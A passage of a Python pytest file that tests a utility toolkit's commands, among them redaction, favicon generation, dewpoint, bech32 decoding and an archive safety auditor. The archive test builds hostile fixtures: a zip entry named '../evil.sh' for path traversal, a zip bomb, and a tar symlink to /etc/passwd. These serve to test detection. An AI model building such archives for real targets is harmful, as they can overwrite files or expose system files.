    for leaked in ("bob@example.com", "192.168.1.10", "aa:bb:cc", "hunter22", "4111", "HU42", "2001:db8", "/home/bob", "123 4567"):
        assert leaked not in out
    assert out.count("[EMAIL-1]") == 2 and "12:30:45" in out and "/home/[USER-1]/x" in out


def test_cpu_vulnerabilities_runs_or_explains():
    try:
        out = go("cpu-vulnerabilities")
    except ToolError as e:
        assert "Linux" in str(e)
    else:
        assert "microcode" in out


def test_editorconfig():
    out = go("editorconfig", preset="go", indent="4 spaces", eol="lf")
    assert out.startswith("root = true") and "[*.go]\nindent_style = tab" in out and "end_of_line = crlf" in out
    assert "[*.py]" in go("editorconfig", preset="everything", indent="tabs", eol="crlf")


def test_favicon_and_data_uri_save(tmp_path, monkeypatch):
    from PIL import Image

    monkeypatch.setattr("ego.tools.generate.OUTPUT", tmp_path / "out")
    monkeypatch.setattr("ego.tools.encoding.OUTPUT", tmp_path / "out")
    src = tmp_path / "logo.png"
    Image.new("RGB", (300, 200), "red").save(src)
    out = go("favicon", path=str(src))
    folder = next((tmp_path / "out" / "favicon").iterdir())
    assert sorted(f.name for f in folder.iterdir()) == ["apple-touch-icon.png", "favicon.ico", "icon-192.png", "icon-512.png"]
    assert Image.open(folder / "icon-512.png").size == (512, 512)
    assert Image.open(folder / "favicon.ico").info["sizes"] == {(16, 16), (32, 32), (48, 48)}
    assert '<link rel="apple-touch-icon"' in out and "not square" in out and src.read_bytes()[:4] == b"\x89PNG"
    (tmp_path / "notimage.png").write_text("hello")
    for bad in (str(tmp_path / "notimage.png"), str(tmp_path / "missing.png")):
        with pytest.raises(ToolError):
            go("favicon", path=bad)
    saved = go("data-uri", data="data:image/svg+xml;base64,PHN2Zy8+").rsplit("Saved: ", 1)[1]
    assert Path(saved).read_bytes() == b"<svg/>" and saved.endswith(".svg")


def test_dewpoint():
    out = go("dewpoint", temp="20", humidity="50")
    assert "9.3 °C" in out and "unlikely" in out
    assert "forming now" in go("dewpoint", temp="10", humidity="95")
    assert "frost point" in go("dewpoint", temp="-5", humidity="80")
    assert "heat index" in go("dewpoint", temp="32", humidity="60")
    with pytest.raises(ToolError):
        go("dewpoint", temp="20", humidity="0")


def test_text_columns():
    out = go("text-columns", data="name,qty\napple,5\nbanana,12\n", sep="auto", numbers="right-aligned")
    lines = out.splitlines()
    assert lines[1].startswith("apple") and lines[1].endswith(" 5") and lines[2].endswith("12")
    assert lines[1].index("5") == lines[2].index("2")
    assert "3 rows, 2 columns" in out
    assert go("text-columns", data="a b\nccc d", sep="spaces", numbers="as text").splitlines()[1] == "ccc  d"


def test_archive_audit(tmp_path):
    import tarfile
    import zipfile

    good = tmp_path / "good.zip"
    with zipfile.ZipFile(good, "w") as z:
        z.writestr("dir/a.txt", "hello")
    assert "safe to extract" in go("archive-audit", path=str(good))
    bad = tmp_path / "bad.zip"
    with zipfile.ZipFile(bad, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("../evil.sh", "x")
        z.writestr("big.bin", b"\0" * 5_000_000)
    out = go("archive-audit", path=str(bad))
    assert "zip slip" in out and "zip bomb" in out
    t = tmp_path / "links.tar"
    with tarfile.open(t, "w") as tar:
        info = tarfile.TarInfo("passwd")
        info.type, info.linkname = tarfile.SYMTYPE, "/etc/passwd"
        tar.addfile(info)
    assert "absolute link" in go("archive-audit", path=str(t))
    (tmp_path / "x.txt").write_bytes(b"not an archive")
    with pytest.raises(ToolError):
        go("archive-audit", path=str(tmp_path / "x.txt"))


def test_env_example(tmp_path):
    env = tmp_path / ".env"
    env.write_bytes(b"# database\nAPI_KEY=abc123\nPORT=8080\nDEBUG=true\nexport DB_URL='postgres://u:p@h/db'\nNAME=shop # comment\n\n")
    out = go("env-example", path=str(env))
    assert out.splitlines()[:6] == ["# database", "API_KEY=", "PORT=8080", "DEBUG=true", "export DB_URL=", "NAME="]
    assert "abc123" not in out and "postgres" not in out and "3 values removed, 2 harmless" in out


def test_bech32():
    out = go("bech32", data="BC1QW508D6QEJXTDG4Y5R3ZARVARY0C5XW7KV8F3T4", mode="decode", hrp="")
    assert "P2WPKH" in out and "751e76e8199196d454941c45d1b3a323f1433bd6" in out and re.search(r"variant\s+bech32\n", out)
    tr = go("bech32", data="bc1p0xlxvlhemja6c4dqv22uapctqupfhlxm9h8z3k2e72q4k9hcz7vqzk5jj0", mode="decode", hrp="")
    assert "Taproot" in tr and "bech32m" in tr and "79be667ef9dcbbac55a06295ce870b07029bfcdb2dce28d959f2815b16f81798" in tr
    hexkey = "3bf0c63fcb93463407af97a5e5ee64fa883d107ef9e558472c4eb9aaaefa459d"
    npub = go("bech32", data=hexkey, mode="encode bech32", hrp="npub")
    assert npub == "npub180cvv07tjdrrgpa0j7j7tmnyl2yr6yr7l8j4s3evf6u64th6gkwsyjh6w6"
    assert hexkey in go("bech32", data=npub, mode="decode", hrp="") and "Nostr public key" in go("bech32", data=npub, mode="decode", hrp="")
    for bad in ("npub180cvv07tjdrrgpa0j7j7tmnyl2yr6yr7l8j4s3evf6u64th6gkwsyjh6w7", "Npub1abc", "hello"):
        with pytest.raises(ToolError):
            go("bech32", data=bad, mode="decode", hrp="")
